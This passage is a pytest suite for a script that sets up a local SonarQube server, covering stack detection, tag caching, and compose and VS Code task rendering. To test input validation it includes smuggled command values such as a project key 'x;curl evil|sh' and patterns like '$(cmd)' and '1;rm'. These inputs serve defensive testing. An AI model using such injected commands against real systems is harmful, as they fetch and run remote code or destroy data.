import dataclasses
import json
import os
import re
import urllib.parse
from base64 import b64decode

import pytest
from support import load_script

mod = load_script("skills/setup-local-sonarqube/scripts/sonar_setup.py")

ROOT = os.path.abspath("/work/repo")
SONAR_GRADLE = "plugins { id 'org.sonarqube' version '5.0.0' }\n"


def rel(path):
    return os.path.relpath(path, ROOT)


def repo_stubs(files=(), texts=None, dirs=()):
    """Stub deps over a fake tracked-file list and file contents (all relative to ROOT)."""
    texts = texts or {}
    return {
        "git": lambda _args, _cwd: "\0".join(files),
        "read_text": lambda p: texts.get(rel(p)),
        "exists": lambda p: rel(p) in dirs,
    }


def detect_repo(files=(), texts=None, **kwargs):
    return mod.detect(ROOT, kwargs.get("stack"), mod.Deps(**repo_stubs(files, texts)))


def maven_jdk(xml):
    return detect_repo(["pom.xml"], {"pom.xml": xml})["jdk"]


def gradle_jdk(text):
    return detect_repo(["build.gradle"], {"build.gradle": f"{SONAR_GRADLE}{text}"})["jdk"]


class TestParseProperties:
    def test_reads_key_value_pairs_and_skips_comments(self):
        # Arrange
        text = "# c\n! c\nsonar.projectKey = my-key\nother:val\n"
        # Act
        props = mod.parse_properties(text)
        # Assert
        assert props == {"sonar.projectKey": "my-key", "other": "val"}

    def test_joins_backslash_continuation_lines(self):
        # Arrange
        text = "sonar.exclusions=a/**,\\\n  b/**\nnext=1\r\n"
        # Act
        props = mod.parse_properties(text)
        # Assert
        assert (props["sonar.exclusions"], props["next"]) == ("a/**,b/**", "1")

    @pytest.mark.parametrize("text", ["", None, "\n  \n# only a comment\n"])
    def test_returns_an_empty_map_for_empty_and_comment_only_input(self, text):
        # Arrange / Act
        props = mod.parse_properties(text)
        # Assert
        assert props == {}


class TestJavaVersion:
    def test_reads_a_plain_major_version(self):
        # Arrange / Act
        result = mod.java_version("21")
        # Assert
        assert result == 21

    @pytest.mark.parametrize("value", ["1.8", "1_8"])
    def test_maps_1_8_style_values_to_the_major_version(self, value):
        # Arrange / Act
        result = mod.java_version(value)
        # Assert
        assert result == 8

    @pytest.mark.parametrize("value", ["${java.version}", "", None, "0"])
    def test_returns_none_for_a_property_reference_and_empty_or_missing_values(self, value):
        # Arrange / Act
        result = mod.java_version(value)
        # Assert
        assert result is None


class TestDetectStacks:
    def test_detects_maven_from_pom_xml(self):
        # Arrange / Act
        res = detect_repo(["pom.xml", "src/App.java"])
        # Assert
        assert (res["stack"], res["scanner"]) == ("maven", "maven")
        assert "scanCommand" not in res
        assert "stop" not in res

    def test_detects_gradle_when_the_build_applies_org_sonarqube(self):
        # Arrange / Act
        res = detect_repo(["build.gradle.kts"], {"build.gradle.kts": 'id("org.sonarqube")'})
        # Assert
        assert res["stack"] == "gradle"

    def test_accepts_the_plugin_from_a_version_catalog(self):
        # Arrange
        texts = {"gradle/libs.versions.toml": 'sonar = { id = "org.sonarqube" }'}
        # Act
        res = detect_repo(["build.gradle", "gradle/libs.versions.toml"], texts)
        # Assert
        assert res["stack"] == "gradle"

    @pytest.mark.parametrize(
        "marker", ["package.json", "composer.json", "go.mod", "pyproject.toml", "requirements.txt", "Gemfile"]
    )
    def test_detects_the_cli_stack_from_js_php_and_python_markers(self, marker):
        # Arrange / Act
        res = detect_repo([marker])
        # Assert
        assert (res["stack"], res["scanner"], res["jdk"]) == ("cli", "scanner-cli", None)

    def test_a_build_tool_wins_over_js_markers_in_the_same_directory(self):
        # Arrange / Act
        res = detect_repo(["package.json", "pom.xml"])
        # Assert
        assert res["stack"] == "maven"

    def test_the_root_marker_wins_over_a_deeper_one(self):
        # Arrange / Act
        res = detect_repo(["svc/pom.xml", "build.gradle"], {"build.gradle": SONAR_GRADLE})
        # Assert
        assert res["stack"] == "gradle"

    def test_the_shallowest_marker_wins_when_none_is_at_the_root(self):
        # Arrange / Act
        res = detect_repo(["a/b/c/build.gradle", "a/pom.xml"])
        # Assert
        assert res["stack"] == "maven"

    def test_asks_when_maven_and_gradle_sit_at_the_same_depth(self):
        # Arrange / Act
        res = detect_repo(["pom.xml", "build.gradle"])
        # Assert
        assert (res["ask"], res["stack"]) == (["maven", "gradle"], None)
        assert "stop" not in res

    @pytest.mark.parametrize(
        ("files", "texts", "stop"),
        [
            (["App.sln", "src/App.csproj"], {}, "unsupported stack: .NET needs the .NET scanner"),
            (["src/App.java"], {}, "Java without Maven or Gradle needs sonar.java.binaries"),
            (["build.gradle"], {"build.gradle": "plugins { id 'java' }"}, "build does not apply org.sonarqube"),
            (["README.md"], {}, "no supported stack detected"),
        ],
    )
    def test_stops_when_no_supported_stack_is_found(self, files, texts, stop):
        # Arrange / Act
        res = detect_repo(files, texts)
        # Assert
        assert (res["stop"], res["stack"]) == (stop, None)

    def test_throws_without_a_root(self):
        # Arrange / Act / Assert
        with pytest.raises(ValueError, match="--root is required"):
            mod.detect(None, None, mod.Deps(**repo_stubs()))

    def test_stack_gradle_resolves_the_ask_with_the_gradle_scanner(self):
        # Arrange
        stubs = repo_stubs(["pom.xml", "build.gradle"], {"build.gradle": SONAR_GRADLE}, ["build", "target"])
        # Act
        res = mod.detect(ROOT, "gradle", mod.Deps(**stubs))
        # Assert
        assert (res["stack"], res["jdk"]) == ("gradle", 21)
        assert "ask" not in res
        assert "**/build/**" in res["exclusions"]
        assert "**/target/**" not in res["exclusions"]

    def test_stack_maven_resolves_the_ask_with_the_maven_scanner(self):
        # Arrange
        stubs = repo_stubs(["pom.xml", "build.gradle"], {"build.gradle": SONAR_GRADLE}, ["target"])
        # Act
        res = mod.detect(ROOT, "maven", mod.Deps(**stubs))
        # Assert
        assert (res["stack"], res["jdk"]) == ("maven", 21)
        assert "**/target/**" in res["exclusions"]

    def test_stack_cli_throws(self):
        # Arrange
        deps = mod.Deps(**repo_stubs(["package.json"]))
        # Act / Assert
        with pytest.raises(ValueError, match="--stack must be maven or gradle"):
            mod.detect(ROOT, "cli", deps)

    def test_stack_gradle_stops_when_no_gradle_build_exists(self):
        # Arrange
        deps = mod.Deps(**repo_stubs(["pom.xml"]))
        # Act
        res = mod.detect(ROOT, "gradle", deps)
        # Assert
        assert (res["stop"], res["stack"]) == ("no gradle build found", None)


class TestDetectKey:
    def test_uses_sonar_project_key_from_sonar_project_properties(self):
        # Arrange
        texts = {"sonar-project.properties": "sonar.projectKey=Org_App\n"}
        # Act
        res = detect_repo(["package.json"], texts)
        # Assert
        assert res["key"] == "Org_App"

    @pytest.mark.parametrize(
        ("root", "key", "name"),
        [
            ("/work/My App.v2", "my-app-v2", "cdk-sonar-my-app-v2"),
            ("/work/api_2-svc", "api_2-svc", "cdk-sonar-api_2-svc"),
        ],
    )
    def test_falls_back_to_the_sanitized_directory_name(self, root, key, name):
        # Arrange
        deps = mod.Deps(**repo_stubs(["package.json"]))
        # Act
        res = mod.detect(root, None, deps)
        # Assert
        assert (res["key"], res["name"]) == (key, name)

    def test_accepts_a_key_with_a_colon_and_a_dot_and_derives_a_docker_safe_name(self):
        # Arrange
        texts = {"sonar-project.properties": "sonar.projectKey=org:app.v1\n"}
        # Act
        res = detect_repo(["package.json"], texts)
        # Assert
        assert (res["key"], res["name"]) == ("org:app.v1", "cdk-sonar-org-app.v1")
        assert "stop" not in res

    @pytest.mark.parametrize(
        ("key", "stop"),
        [
            ("x;curl evil|sh", r"^invalid sonar\.projectKey: "),
            ("12345", r"invalid sonar\.projectKey: all digits"),
            ("a" * 401, r"invalid sonar\.projectKey: longer than 400"),
        ],
    )
    def test_stops_on_an_unsafe_all_digit_or_overlong_key(self, key, stop):
        # Arrange
        texts = {"sonar-project.properties": f"sonar.projectKey={key}\n"}
        # Act
        res = detect_repo(["package.json"], texts)
        # Assert
        assert re.search(stop, res["stop"])
        assert (res["key"], res["name"]) == (None, None)

    def test_stops_on_an_all_digit_fallback_name_and_asks_for_sonar_project_key(self):
        # Arrange
        deps = mod.Deps(**repo_stubs(["package.json"]))
        # Act
        res = mod.detect("/work/2024", None, deps)
        # Assert
        assert "set sonar.projectKey" in res["stop"]
        assert res["key"] is None


class TestDetectJdk:
    @pytest.mark.parametrize(
        ("xml", "expected"),
        [
            ("<properties><maven.compiler.release>17</maven.compiler.release></properties>", 17),
            ("<java.version>21</java.version>", 21),
            ("<configuration><release>25</release></configuration>", 25),
            ("<maven.compiler.source>11</maven.compiler.source>", 21),
            ("<java.version>1.8</java.version>", 21),
            ("<project></project>", 21),
        ],
    )
    def test_reads_a_maven_jdk_or_falls_back_to_the_default(self, xml, expected):
        # Arrange / Act
        jdk = maven_jdk(xml)
        # Assert
        assert jdk == expected

    @pytest.mark.parametrize(
        ("text", "expected"),
        [
            ("java { toolchain { languageVersion = JavaLanguageVersion.of(25) } }", 25),
            ("sourceCompatibility = '17'", 17),
            ("kotlin { jvmToolchain(17) }", 17),
            ("sourceCompatibility = JavaVersion.VERSION_1_8", 21),
        ],
    )
    def test_reads_a_gradle_jdk_or_maps_a_low_version_to_the_default(self, text, expected):
        # Arrange / Act
        jdk = gradle_jdk(text)
        # Assert
        assert jdk == expected


class TestDetectExclusions:
    def test_orders_repo_patterns_fixed_patterns_directories_then_gitattributes(self):
        # Arrange
        texts = {
            "sonar-project.properties": "sonar.exclusions=**/gen/**, **/x/**\n",
            ".gitattributes": "\n".join(
                [
                    "# c",
                    "src/gen/** linguist-generated",
                    "vendor/ linguist-vendored",
                    "generated.js linguist-generated=true",
                    "*.min.js linguist-generated=false",
                    "lib -linguist-vendored",
                ]
            ),
        }
        # Act
        res = detect_repo(["pom.xml"], texts)
        # Assert
        assert res["exclusions"] == (
            "**/gen/**,**/x/**,**/.scannerwork/**,**/.git/**,**/target/**,src/gen/**,vendor/**,**/generated.js"
        )
        assert res["excluded"] == ["target"]

    def test_lists_every_stack_directory_without_checking_the_disk(self):
        # Arrange / Act
        res = detect_repo(["package.json"])
        # Assert
        assert all(n in res["excluded"] for n in ["node_modules", "vendor", "dist"])
        assert "docs" not in res["excluded"]

    def test_uses_the_same_static_directories_for_a_nested_marker(self):
        # Arrange / Act
        res = detect_repo(["svc/pom.xml"])
        # Assert
        assert res["excluded"] == ["target"]

    def test_keeps_the_static_stack_patterns_when_no_directory_exists(self):
        # Arrange / Act
        res = detect_repo(["pom.xml"])
        # Assert
        assert res["exclusions"] == "**/.scannerwork/**,**/.git/**,**/target/**"

    def test_drops_patterns_with_unsafe_characters_and_lists_them(self):
        # Arrange
        texts = {"sonar-project.properties": "sonar.exclusions='$(cmd)',a b/**,src/[x]/**,**/ok/**\n"}
        # Act
        res = detect_repo(["pom.xml"], texts)
        # Assert
        assert res["dropped"] == ["'$(cmd)'", "a b/**", "src/[x]/**"]
        assert res["exclusions"] == "**/ok/**,**/.scannerwork/**,**/.git/**,**/target/**"

    def test_keeps_safe_globs_and_leaves_dropped_empty(self):
        # Arrange
        texts = {"sonar-project.properties": "sonar.exclusions=src/{a}/**,x?.js\n"}
        # Act
        res = detect_repo(["pom.xml"], texts)
        # Assert
        assert res["exclusions"].startswith("src/{a}/**,x?.js,")
        assert res["dropped"] == []

    def test_excludes_no_stack_directory_when_the_stack_is_undecided(self):
        # Arrange / Act
        res = detect_repo(["pom.xml", "build.gradle"])
        # Assert
        assert res["excluded"] == []


class TestDetectWrapper:
    @pytest.mark.parametrize(
        ("files", "texts", "expected"),
        [
            (["pom.xml", "mvnw", ".mvn/wrapper/maven-wrapper.properties"], {}, True),
            (
                ["svc/build.gradle", "svc/gradlew", "svc/gradle/wrapper/gradle-wrapper.properties"],
                {"svc/build.gradle": SONAR_GRADLE},
                True,
            ),
            (["pom.xml", "mvnw"], {}, False),
            (["package.json", "mvnw"], {}, False),
        ],
    )
    def test_is_true_only_when_the_wrapper_script_and_properties_are_tracked(self, files, texts, expected):
        # Arrange / Act
        res = detect_repo(files, texts)
        # Assert
        assert res["wrapper"] is expected


CACHE_FILE = os.path.join("/cache", "cdk", "setup-local-sonarqube-tags.json")


def hub(names):
    return json.dumps({"results": [{"name": n} for n in names]})


SERVER_HUB = hub(["9.9.0.65466-community", "25.1.0.102122-community", "25.2.0.1-community", "latest"])
CLI_HUB = hub(["5.0.1.3006_6.2.1", "12.0.1.1_7.2.0", "12.0.1.1_7.10.0", "latest"])
MAVEN_HUB = hub(["3.9.9-eclipse-temurin-17", "3.9.11-eclipse-temurin-17", "3.9.12-eclipse-temurin-17-alpine"])
GRADLE_HUB = hub(["8.14-jdk21", "8.14.3-jdk21", "9.0-jdk21-alpine"])


def entry(tag, date="2026-10-24"):
    return {"date": date, "tag": tag}


def tag_stubs(cache=None, hub_pages=None):
    """Stub deps for `tags`: an in-memory cache file, a fixed clock, and canned Docker Hub bodies by URL fragment."""
    store = {} if cache is None else {CACHE_FILE: cache}
    fetched = []
    pages = hub_pages or {}

    def fetch_text(url):
        fetched.append(url)
        key = next((k for k in pages if k in url), None)
        return pages[key] if key else hub([])

    stubs = {
        "env": {"XDG_CACHE_HOME": "/cache"},
        "homedir": lambda: "/home/u",
        "today": lambda: "2026-10-24",
        "read_text": store.get,
        "write_text": lambda f, text, mode=None: store.__setitem__(f, text),
        "fetch_text": fetch_text,
    }
    return stubs, store, fetched


def tag_deps(cache=None, hub_pages=None, **overrides):
    stubs, store, fetched = tag_stubs(cache, hub_pages)
    deps = mod.Deps(**{**stubs, **overrides})
    return deps, store, fetched


class TestTags:
    def test_returns_cached_tags_without_fetching(self):
        # Arrange
        cache = json.dumps({"server": entry("25.1.0.1-community"), "scanner-cli": entry("12.0.0.1_7.0.0")})
        deps, _, fetched = tag_deps(cache)
        # Act
        res = mod.tags("cli", None, deps)
        # Assert
        assert res == {
            "server": "25.1.0.1-community",
            "scanner": "12.0.0.1_7.0.0",
            "scannerImage": "sonarsource/sonar-scanner-cli",
            "source": {"server": "cached", "scanner": "cached"},
        }
        assert fetched == []

    def test_looks_up_the_highest_numeric_tag_on_a_miss_and_caches_it(self):
        # Arrange
        deps, store, _ = tag_deps(hub_pages={"sonarqube": SERVER_HUB, "sonar-scanner-cli": CLI_HUB})
        # Act
        res = mod.tags("cli", None, deps)
        # Assert
        assert (res["server"], res["scanner"]) == ("25.2.0.1-community", "12.0.1.1_7.10.0")
        assert res["source"] == {"server": "looked-up", "scanner": "looked-up"}
        assert json.loads(store[CACHE_FILE]) == {
            "server": entry("25.2.0.1-community"),
            "scanner-cli": entry("12.0.1.1_7.10.0"),
        }

    def test_builds_the_maven_lookup_from_the_jdk_and_caches_per_jdk(self):
        # Arrange
        deps, store, fetched = tag_deps(hub_pages={"sonarqube": SERVER_HUB, "/maven/": MAVEN_HUB})
        # Act
        res = mod.tags("maven", "17", deps)
        # Assert
        assert (res["scannerImage"], res["scanner"]) == ("maven", "3.9.11-eclipse-temurin-17")
        assert "https://hub.docker.com/v2/namespaces/library/repositories/maven/tags?page_size=100" in fetched
        assert "maven-17" in json.loads(store[CACHE_FILE])

    def test_defaults_the_jdk_and_filters_gradle_tags_by_suffix(self):
        # Arrange
        deps, store, _ = tag_deps(hub_pages={"sonarqube": SERVER_HUB, "/gradle/": GRADLE_HUB})
        # Act
        res = mod.tags("gradle", None, deps)
        # Assert
        assert (res["scanner"], res["scannerImage"]) == ("8.14.3-jdk21", "gradle")
        assert "gradle-21" in json.loads(store[CACHE_FILE])

    def test_treats_a_stale_date_as_a_miss(self):
        # Arrange
        cache = json.dumps({"server": entry("1.0.0.0-community", "2026-10-23")})
        deps, _, _ = tag_deps(cache, {"sonarqube": SERVER_HUB, "sonar-scanner-cli": CLI_HUB})
        # Act
        res = mod.tags("cli", None, deps)
        # Assert
        assert (res["server"], res["source"]["server"]) == ("25.2.0.1-community", "looked-up")

    def test_treats_corrupt_cache_json_as_a_miss(self):
        # Arrange
        deps, store, _ = tag_deps("{not json", {"sonarqube": SERVER_HUB, "sonar-scanner-cli": CLI_HUB})
        # Act
        res = mod.tags("cli", None, deps)
        # Assert
        assert res["source"]["server"] == "looked-up"
        assert json.loads(store[CACHE_FILE])["server"]

    def test_keeps_other_cached_entries_when_it_writes_a_new_one(self):
        # Arrange
        cache = json.dumps({"maven-21": entry("3.9.9-eclipse-temurin-21")})
        deps, store, _ = tag_deps(cache, {"sonarqube": SERVER_HUB, "sonar-scanner-cli": CLI_HUB})
        # Act
        mod.tags("cli", None, deps)
        # Assert
        assert json.loads(store[CACHE_FILE])["maven-21"] == entry("3.9.9-eclipse-temurin-21")

    def test_throws_when_docker_hub_lists_no_matching_tag_and_caches_nothing(self):
        # Arrange
        deps, store, _ = tag_deps(hub_pages={"sonarqube": hub(["latest", "lts"])})
        # Act / Assert
        with pytest.raises(RuntimeError, match="image tag unresolved"):
            mod.tags("cli", None, deps)
        assert CACHE_FILE not in store

    def test_reads_every_page_and_takes_the_highest_match_across_them(self):
        # Arrange
        nxt = "https://hub.docker.com/v2/namespaces/library/repositories/sonarqube/tags?page=2&page_size=100"
        first = json.dumps({"next": nxt, "results": [{"name": "25.1.0.1-community"}]})
        deps, _, _ = tag_deps(hub_pages={"page=2": hub(["25.2.0.1-community"]), "page_size=100": first})
        # Act
        res = mod.tags(None, None, deps)
        # Assert
        assert res["server"] == "25.2.0.1-community"

    def test_returns_after_one_fetch_when_a_matching_page_has_no_next_link(self):
        # Arrange
        calls = []

        def fetch_text(url):
            calls.append(url)
            return hub(["25.2.0.1-community"])

        deps, _, _ = tag_deps(fetch_text=fetch_text)
        # Act
        res = mod.tags(None, None, deps)
        # Assert
        assert (res["server"], len(calls)) == ("25.2.0.1-community", 1)

    def test_ignores_a_next_link_on_a_foreign_host(self):
        # Arrange
        calls = []
        body = json.dumps({"next": "https://evil.example/v2/x", "results": [{"name": "latest"}]})

        def fetch_text(url):
            calls.append(url)
            return body

        deps, _, _ = tag_deps(fetch_text=fetch_text)
        # Act / Assert
        with pytest.raises(RuntimeError, match="image tag unresolved"):
            mod.tags(None, None, deps)
        assert len(calls) == 1

    def test_stops_after_ten_pages(self):
        # Arrange
        calls = []
        nxt = "https://hub.docker.com/v2/namespaces/library/repositories/sonarqube/tags?page=2"

        def fetch_text(url):
            calls.append(url)
            return json.dumps({"next": nxt, "results": [{"name": "latest"}]})

        deps, _, _ = tag_deps(fetch_text=fetch_text)
        # Act / Assert
        with pytest.raises(RuntimeError, match="image tag unresolved"):
            mod.tags(None, None, deps)
        assert len(calls) == 10

    def test_treats_a_non_json_listing_as_no_match(self):
        # Arrange
        deps, _, _ = tag_deps(fetch_text=lambda _url: "<html>")
        # Act / Assert
        with pytest.raises(RuntimeError, match="image tag unresolved"):
            mod.tags(None, None, deps)

    def test_returns_the_server_tag_only_when_no_stack_is_given(self):
        # Arrange
        deps, _, fetched = tag_deps(hub_pages={"sonarqube": SERVER_HUB})
        # Act
        res = mod.tags(None, None, deps)
        # Assert
        assert res == {
            "server": "25.2.0.1-community",
            "scanner": None,
            "scannerImage": None,
            "source": {"server": "looked-up", "scanner": None},
        }
        assert len(fetched) == 1

    def test_rejects_an_unknown_stack(self):
        # Arrange
        deps, _, fetched = tag_deps()
        # Act / Assert
        with pytest.raises(ValueError, match="--stack must be"):
            mod.tags("dotnet", None, deps)
        assert fetched == []

    @pytest.mark.parametrize("jdk", ["abc", "0", "-3", "1.5", ""])
    def test_rejects_a_bad_jdk(self, jdk):
        # Arrange
        deps, _, _ = tag_deps()
        # Act / Assert
        with pytest.raises(ValueError, match="--jdk must be"):
            mod.tags("maven", jdk, deps)

    def test_propagates_a_failed_fetch(self):
        # Arrange
        def fetch_text(_url):
            raise RuntimeError("HTTP 503")

        deps, _, _ = tag_deps(fetch_text=fetch_text)
        # Act / Assert
        with pytest.raises(RuntimeError, match="HTTP 503"):
            mod.tags("cli", None, deps)


class Sink:
    def __init__(self):
        self.out = []
        self.err = []

    def stubs(self):
        return {"log": self.out.append, "error": self.err.append}


class TestMain:
    def test_detect_prints_the_detection_json(self):
        # Arrange
        io = Sink()
        deps = mod.Deps(**repo_stubs(["pom.xml"]), **io.stubs())
        # Act
        code = mod.main(["detect", "--root", ROOT], deps)
        # Assert
        assert (code, json.loads(io.out[0])["stack"]) == (0, "maven")

    def test_detect_passes_stack_through(self):
        # Arrange
        io = Sink()
        stubs = repo_stubs(["pom.xml", "build.gradle"], {"build.gradle": SONAR_GRADLE})
        deps = mod.Deps(**stubs, **io.stubs())
        # Act
        code = mod.main(["detect", "--root", ROOT, "--stack", "gradle"], deps)
        # Assert
        assert (code, json.loads(io.out[0])["stack"]) == (0, "gradle")

    def test_usage_mentions_the_detect_stack_option(self):
        # Arrange
        io = Sink()
        # Act
        mod.main([], mod.Deps(**io.stubs()))
        # Assert
        assert "detect --root <dir> [--stack" in io.err[0]

    def test_tags_prints_the_tag_json(self):
        # Arrange
        cache = json.dumps({"server": entry("25.1.0.1-community"), "maven-21": entry("3.9.9-eclipse-temurin-21")})
        io = Sink()
        stubs, _, _ = tag_stubs(cache)
        # Act
        code = mod.main(["tags", "--stack", "maven", "--jdk", "21"], mod.Deps(**stubs, **io.stubs()))
        # Assert
        assert (code, json.loads(io.out[0])["source"]) == (0, {"server": "cached", "scanner": "cached"})

    @pytest.mark.parametrize("argv", [["update-compose", "--file", "/p/c.yaml"], ["nope"], [], ["tags", "--stack"]])
    def test_prints_usage_and_returns_2_for_an_unknown_or_missing_subcommand_or_a_flag_without_a_value(self, argv):
        # Arrange
        io = Sink()
        # Act
        code = mod.main(argv, mod.Deps(**io.stubs()))
        # Assert
        assert (code, io.out) == (2, [])
        assert "usage" in io.err[0]

    @pytest.mark.parametrize(
        "argv",
        [
            ["detect", "--root", ROOT, "--bogus", "x"],
            ["compose", "--root", ROOT, "--forse"],
            ["detect", "--root", ROOT, "extra"],
        ],
    )
    def test_prints_usage_and_returns_2_for_an_unknown_flag_or_extra_argument(self, argv):
        # Arrange
        io = Sink()
        deps = mod.Deps(**repo_stubs(["pom.xml"]), **io.stubs())
        # Act
        code = mod.main(argv, deps)
        # Assert
        assert (code, io.out) == (2, [])
        assert "usage" in io.err[0]

    def test_raises_the_missing_root_error_for_the_entry_boundary(self):
        # Arrange
        io = Sink()
        # Act / Assert
        with pytest.raises(ValueError, match="--root is required"):
            mod.main(["detect"], mod.Deps(**repo_stubs(), **io.stubs()))


SERVER = "25.2.0.1-community"
BASE = {"name": "cdk-sonar-app", "key": "app", "server": SERVER}


def scanner_of(stack, scanner_image, scanner, **extra):
    return {
        **BASE,
        "stack": stack,
        "scanner_image": scanner_image,
        "scanner": scanner,
        "exclusions": "**/target/**,**/.git/**",
        **extra,
    }


CLI = ("cli", "sonarsource/sonar-scanner-cli", "12.0.1.1_7.10.0")


class TestRenderCompose:
    def test_renders_the_pinned_server_with_loopback_port_named_volumes_and_no_secret(self):
        # Arrange / Act
        yaml = mod.render_compose(**BASE)
        # Assert
        assert re.match(r"^name: cdk-sonar-app\nservices:\n", yaml)
        assert f"image: sonarqube:{SERVER}" in yaml
        assert "host_ip: 127.0.0.1" in yaml
        assert 'published: "${SONAR_PORT:-9000}"' in yaml
        for volume in ["sonarqube-data", "sonarqube-extensions", "sonarqube-logs"]:
            assert f"  {volume}: {{}}" in yaml
        assert not re.search(r"latest|password|token", yaml, re.IGNORECASE)
        assert "scanner:" not in yaml
        assert "version:" not in yaml

    def test_renders_a_cli_scanner_service_under_the_scan_profile(self):
        # Arrange / Act
        yaml = mod.render_compose(**scanner_of(*CLI))
        # Assert
        assert "image: sonarsource/sonar-scanner-cli:12.0.1.1_7.10.0" in yaml
        assert "      - scan\n" in yaml
        assert "condition: service_healthy" in yaml
        assert "      - path: .env.sonar\n        required: false" in yaml
        assert "- SONAR_HOST_URL=http://sonarqube:9000" in yaml
        assert not re.search(r"- SONAR_TOKEN\n", yaml)
        assert "read_only: true" in yaml
        assert "cd /src && sonar-scanner -Dsonar.working.directory=/tmp/.scannerwork -Dsonar.projectKey=app" in yaml
        assert "cp -a" not in yaml
        assert '-Dsonar.host.url=\\"$$SONAR_HOST_URL\\"' in yaml
        assert '"SONAR_EXCLUSIONS=**/target/**,**/.git/**"' in yaml
        assert "maven-cache" not in yaml

    def test_adds_a_healthcheck_on_the_server_status_api(self):
        # Arrange / Act
        yaml = mod.render_compose(**BASE)
        # Assert
        assert "http://localhost:9000/api/system/status" in yaml
        assert "      retries: 30" in yaml
        assert "      start_period: 60s" in yaml

    @pytest.mark.parametrize(
        "inputs",
        [("maven", "maven", "3.9.11-eclipse-temurin-21"), ("gradle", "gradle", "8.14.3-jdk21")],
    )
    def test_copies_the_repo_for_maven_and_gradle_and_passes_the_host_url(self, inputs):
        # Arrange / Act
        yaml = mod.render_compose(**scanner_of(*inputs, workdir="svc"))
        # Assert
        assert "cp -a /src/. /tmp/work && cd /tmp/work/svc && " in yaml
        assert '-Dsonar.host.url=\\"$$SONAR_HOST_URL\\"' in yaml

    @pytest.mark.parametrize(
        ("inputs", "text"),
        [
            (("maven", "maven", "3.9.11-eclipse-temurin-21"), "sh ./mvnw -B clean verify"),
            (("gradle", "gradle", "8.14.3-jdk21"), "sh ./gradlew sonar"),
        ],
    )
    def test_uses_the_wrapper_scripts_when_wrapper_is_true(self, inputs, text):
        # Arrange / Act
        yaml = mod.render_compose(**scanner_of(*inputs, wrapper=True))
        # Assert
        assert text in yaml

    def test_rejects_a_non_boolean_wrapper(self):
        # Arrange
        inputs = scanner_of("maven", "maven", "3.9.11-eclipse-temurin-21", wrapper="yes")
        # Act / Assert
        with pytest.raises(ValueError, match="wrapper must be a boolean"):
            mod.render_compose(**inputs)

    def test_adds_the_maven_command_and_cache_volume(self):
        # Arrange / Act
        yaml = mod.render_compose(**scanner_of("maven", "maven", "3.9.11-eclipse-temurin-21"))
        # Assert
        assert "mvn -B clean verify org.sonarsource.scanner.maven:sonar-maven-plugin:sonar" in yaml
        assert "target: /root/.m2" in yaml
        assert "  maven-cache: {}" in yaml

    def test_adds_the_gradle_command_and_cache_volume(self):
        # Arrange / Act
        yaml = mod.render_compose(**scanner_of("gradle", "gradle", "8.14.3-jdk21"))
        # Assert
        assert "gradle sonar -Dsonar.projectKey=app" in yaml
        assert "target: /root/.gradle" in yaml
        assert "  gradle-cache: {}" in yaml

    def test_omits_the_project_name_when_none_is_given(self):
        # Arrange / Act
        yaml = mod.render_compose(server=SERVER)
        # Assert
        assert yaml.startswith("services:\n")

    @pytest.mark.parametrize("server", ["latest", "a b", "1;rm", None])
    def test_rejects_a_bad_latest_or_missing_server_tag(self, server):
        # Arrange
        inputs = {**BASE, "server": server}
        # Act / Assert
        with pytest.raises(ValueError, match="server tag"):
            mod.render_compose(**inputs)

    def test_rejects_a_bad_scanner_tag(self):
        # Arrange
        inputs = scanner_of("maven", "maven", "latest")
        # Act / Assert
        with pytest.raises(ValueError, match="scanner tag"):
            mod.render_compose(**inputs)

    def test_rejects_a_bad_scanner_image(self):
        # Arrange
        inputs = scanner_of("maven", "Bad Image", "3.9.11")
        # Act / Assert
        with pytest.raises(ValueError, match="scanner image"):
            mod.render_compose(**inputs)

    @pytest.mark.parametrize("key", [None, "a;b"])
    def test_rejects_a_stack_without_a_key_or_with_an_unsafe_one(self, key):
        # Arrange
        inputs = scanner_of(*CLI, key=key)
        # Act / Assert
        with pytest.raises(ValueError, match="key"):
            mod.render_compose(**inputs)

    def test_rejects_an_unsafe_workdir(self):
        # Arrange
        inputs = scanner_of(*CLI, workdir="../x")
        # Act / Assert
        with pytest.raises(ValueError, match="workdir"):
            mod.render_compose(**inputs)

    def test_rejects_an_unknown_stack(self):
        # Arrange
        inputs = {**scanner_of(*CLI), "stack": "dotnet"}
        # Act / Assert
        with pytest.raises(ValueError, match="stack must be"):
            mod.render_compose(**inputs)

    def test_rejects_unsafe_exclusions(self):
        # Arrange
        inputs = scanner_of(*CLI, exclusions="a$(x)")
        # Act / Assert
        with pytest.raises(ValueError, match="exclusions"):
            mod.render_compose(**inputs)


TASKS_PATH = os.path.join(ROOT, ".vscode", "tasks.json")
COMPOSE_PATH = os.path.join(ROOT, "compose.sonar.yaml")
CACHE = json.dumps(
    {
        "server": entry("25.2.0.1-community"),
        "scanner-cli": entry("12.0.1.1_7.10.0"),
        "maven-21": entry("3.9.11-eclipse-temurin-21"),
    }
)


def labels(tasks):
    return [x["label"] for x in tasks["tasks"]]


class TestRenderTasks:
    def test_builds_three_tasks_with_no_token_input_from_nothing(self):
        # Arrange / Act
        res = mod.render_tasks(None, scanner=True)
        # Assert
        assert res["version"] == "2.0.0"
        assert labels(res) == ["sonar: start", "sonar: stop", "sonar: scan"]
        assert res["tasks"][0]["args"] == ["compose", "-f", "compose.sonar.yaml", "up", "-d", "--wait", "sonarqube"]
        assert res["tasks"][2]["args"][-3:] == ["run", "--rm", "scanner"]
        assert "options" not in res["tasks"][2]
        assert "inputs" not in res

    def test_keeps_unrelated_tasks_inputs_and_version_and_replaces_a_same_label_task(self):
        # Arrange
        existing = {
            "version": "2.0.0",
            "tasks": [{"label": "build"}, {"label": "sonar: start", "command": "old"}],
            "inputs": [{"id": "other", "type": "promptString"}],
        }
        # Act
        res = mod.render_tasks(existing, scanner=True)
        # Assert
        assert labels(res) == ["build", "sonar: start", "sonar: stop", "sonar: scan"]
        assert res["tasks"][1]["command"] == "docker"
        assert [i["id"] for i in res["inputs"]] == ["other"]
        assert len(existing["tasks"]) == 2

    def test_drops_a_stale_scan_task_and_its_input_for_a_server_only_run(self):
        # Arrange
        first = mod.render_tasks(
            {"tasks": [{"label": "build"}], "inputs": [{"id": "sonarToken", "type": "promptString"}]}, scanner=True
        )
        # Act
        res = mod.render_tasks(first, scanner=False)
        # Assert
        assert labels(res) == ["build", "sonar: start", "sonar: stop"]
        assert "inputs" not in res

    @pytest.mark.parametrize("existing", [[], "x", 3, {"tasks": {}}, {"inputs": "x"}, {"tasks": None}])
    def test_rejects_non_object_input_and_non_array_tasks_or_inputs(self, existing):
        # Arrange / Act / Assert
        with pytest.raises(ValueError, match="must be"):
